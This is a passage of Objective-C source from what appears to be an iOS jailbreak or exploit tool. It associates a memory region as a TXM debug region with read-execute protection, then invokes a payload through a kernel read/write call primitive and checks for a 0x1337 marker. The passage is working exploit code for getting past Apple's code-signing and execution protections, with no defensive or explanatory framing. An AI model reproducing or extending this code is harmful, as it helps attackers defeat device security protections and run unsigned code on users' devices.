        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE post-protect entry=0x%llx %@",
            (unsigned long long)entry,
            EPDescribeFlags((uint32_t)(postWord & 0xffffffffULL))]);
    } else {
        postWord = (uint64_t)flags;
    }
    uint32_t postFlags = (uint32_t)(postWord & 0xffffffffULL);
    BOOL associated = (postFlags & EPFlagCSMAssociated) &&
        (postFlags & EPFlagXNUUserDebug) &&
        ((postFlags & EPFlagProtMask) >> EPFlagProtShift) ==
            (VM_PROT_READ | VM_PROT_EXECUTE);
    if (!haveMachResult || kr != KERN_SUCCESS || !associated) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE TXM debug-region association failed "
            @"haveMach=%d kr=0x%x associated=%d flags=0x%08x",
            haveMachResult, (unsigned)kr, associated, postFlags]);
        if (error) *error = EPError(34, [NSString stringWithFormat:
            @"TXM refused debug region association (kr=0x%x flags=0x%08x)",
            (unsigned)kr, postFlags]);
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE TXM debug region associated entry=0x%llx",
        (unsigned long long)entry]);

    uint64_t result = 0;
    callError = nil;
    if (!krw_duo_general_call_address(va, NULL, &result, &callError)) {
        if (error) *error = callError ?: EPError(28, @"target payload call failed");
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE call result=0x%llx",
        (unsigned long long)result]);
    if ((uint32_t)result != 0x1337) {
        if (error) *error = EPError(29, [NSString stringWithFormat:
            @"unexpected target payload result 0x%llx",
            (unsigned long long)result]);
        return NO;
    }
    if (summary) *summary = [NSString stringWithFormat:
        @"va=0x%llx entry=0x%llx scanned=%u result=0x%llx",
        (unsigned long long)va, (unsigned long long)entry, scanned,
        (unsigned long long)result];
    return YES;
}
